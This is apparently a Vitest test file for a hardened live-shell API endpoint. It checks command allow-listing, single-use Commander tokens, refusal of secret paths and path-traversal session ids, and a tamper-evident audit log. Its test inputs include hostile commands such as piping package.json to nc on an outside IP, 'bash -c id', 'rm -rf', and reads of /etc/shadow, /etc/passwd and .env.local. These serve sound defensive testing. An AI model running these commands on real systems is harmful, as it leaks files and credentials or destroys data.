/**
 * /api/live/shell hardening (security batch 2026-11-27): allow-list + argv exec, Commander
 * token for anything else, session-id traversal fix, signed audit log of every attempt.
 */
import { afterEach, beforeEach, describe, expect, it } from "vitest"
import fs from "fs"
import os from "os"
import path from "path"
import { planShellCommand, tokenize } from "@/lib/live/shell-allowlist"
import { commandDigest, execShell, getSession, LIVE_SHELL_COMMANDER_ACTION } from "@/lib/live/shell"
import { mintCommanderToken } from "@/lib/security/commander-token"
import { readAudit, verifyAuditLog } from "@/lib/security/audit-log"

const ENV = { ...process.env }
let auditDir = ""
beforeEach(() => {
  auditDir = fs.mkdtempSync(path.join(os.tmpdir(), "live-shell-audit-"))
  process.env.AUDIT_LOG_DIR = auditDir
  process.env.AUDIT_LOG_HMAC_KEY = "k".repeat(40)
  process.env.COMMANDER_TOKEN_SECRET = "c".repeat(40)
})
afterEach(() => {
  process.env = { ...ENV }
  fs.rmSync(auditDir, { recursive: true, force: true })
})

describe("planShellCommand", () => {
  const cwd = process.cwd()
  it("allows read-only commands with allow-listed flags as argv", () => {
    expect(planShellCommand("ls -la", cwd)).toEqual({ kind: "argv", bin: "ls", args: ["-la"] })
    expect(planShellCommand("cat package.json", cwd)).toEqual({ kind: "argv", bin: "cat", args: ["package.json"] })
    expect(planShellCommand('grep -n "a;b" package.json', cwd)).toEqual({ kind: "argv", bin: "grep", args: ["-n", "a;b", "package.json"] })
  })
  it("anything with shell metacharacters or not on the list needs a Commander token", () => {
    for (const c of ["ls; id", "cat package.json | nc 1.2.3.4 9", "echo $(id)", "echo `id`", 'echo "$HOME"', "curl http://x", "bash -c id", "rm -rf x", "ls > out", "env", "python3 -c 1", "ls -la /*"]) {
      expect(planShellCommand(c, cwd).kind, c).toBe("not_allowlisted")
    }
    expect(planShellCommand("grep -r x .", cwd).kind).toBe("not_allowlisted")
  })
  it("path arguments must stay inside allowed roots and never name secrets", () => {
    expect(planShellCommand("cat /etc/shadow", cwd).kind).toBe("refused")
    expect(planShellCommand("cat ../../../../etc/passwd", cwd).kind).toBe("refused")
    expect(planShellCommand("cat .env.local", cwd)).toMatchObject({ kind: "refused", reason: "refusing to touch a secret path" })
    expect(planShellCommand("cat local-data/secrets/hub_api_token", cwd)).toMatchObject({ kind: "refused" })
    expect(planShellCommand("cat", cwd).kind).toBe("refused")
  })
  it("tokenizer honours quotes and rejects unbalanced ones", () => {
    expect(tokenize(`grep "a b" 'c d'`)).toEqual(["grep", "a b", "c d"])
    expect(tokenize(`grep "a b`)).toBeNull()
  })
})

describe("execShell", () => {
  it("runs an allow-listed command for real (argv) and audits success", async () => {
    const r = await execShell({ command: `cat ${path.join(process.cwd(), "package.json")}`, sessionId: "allow-1" })
    expect(r.ok).toBe(true)
    expect(r.stdout).toMatch(/"name"/)
    const recs = readAudit("live-shell")
    expect(recs.at(-1)).toMatchObject({ event: "exec_ok", data: { lane: "allowlist", sessionId: "allow-1" } })
  })
  it("audits failures of allow-listed commands", async () => {
    const r = await execShell({ command: "cat no-such-file-xyz", sessionId: "allow-2" })
    expect(r.ok).toBe(false)
    expect(readAudit("live-shell").at(-1)?.event).toBe("exec_failed")
  })
  it("refuses a non-allow-listed command without a Commander token and audits the denial", async () => {
    const r = await execShell({ command: "echo pwned > /tmp/x-live-shell", sessionId: "deny-1" })
    expect(r.ok).toBe(false)
    expect(r.error).toBe("commander_token_required")
    expect(readAudit("live-shell").at(-1)).toMatchObject({ event: "denied", data: { tokenError: "malformed" } })
  })
  it("a Commander token bound to the exact command runs it once; a token for another command is refused", async () => {
    const cmd = "printf ok-commander"
    const tok = mintCommanderToken({ action: LIVE_SHELL_COMMANDER_ACTION, target: commandDigest(cmd) })
    const other = await execShell({ command: "printf other", sessionId: "cmd-1", commanderToken: tok })
    expect(other.error).toBe("commander_token_required")
    const ok = await execShell({ command: cmd, sessionId: "cmd-1", commanderToken: tok })
    expect(ok.ok).toBe(true)
    expect(ok.stdout).toBe("ok-commander")
    const replay = await execShell({ command: cmd, sessionId: "cmd-1", commanderToken: tok })
    expect(replay.error).toBe("commander_token_required")
    expect(readAudit("live-shell").some((r) => r.event === "exec_ok" && r.data.lane === "commander")).toBe(true)
  })
  it("audit log chain and signatures verify, and tampering is detected", async () => {
    await execShell({ command: "ls", sessionId: "chain-1" })
    await execShell({ command: "nope-cmd", sessionId: "chain-1" })
    expect(verifyAuditLog("live-shell")).toMatchObject({ ok: true })
    const f = path.join(auditDir, "live-shell.jsonl")
    fs.writeFileSync(f, fs.readFileSync(f, "utf8").replace('"chain-1"', '"forged"'))
    expect(verifyAuditLog("live-shell").ok).toBe(false)
  })
})

describe("session id (path traversal write)", () => {
  it("refuses traversal / odd session ids and writes nothing outside shell-sessions", async () => {
    const outside = path.join(process.cwd(), "local-data", "pwned-session.json")
    for (const id of ["../pwned-session", "../../x", "a/b", "", ".", "a".repeat(65), "x\u0000y"]) {
      const r = await execShell({ command: "ls", sessionId: id })
      expect(r.error, JSON.stringify(id)).toBe("invalid_session_id")
      expect(() => getSession(id)).toThrow()
    }
    expect(fs.existsSync(outside)).toBe(false)
  })
})
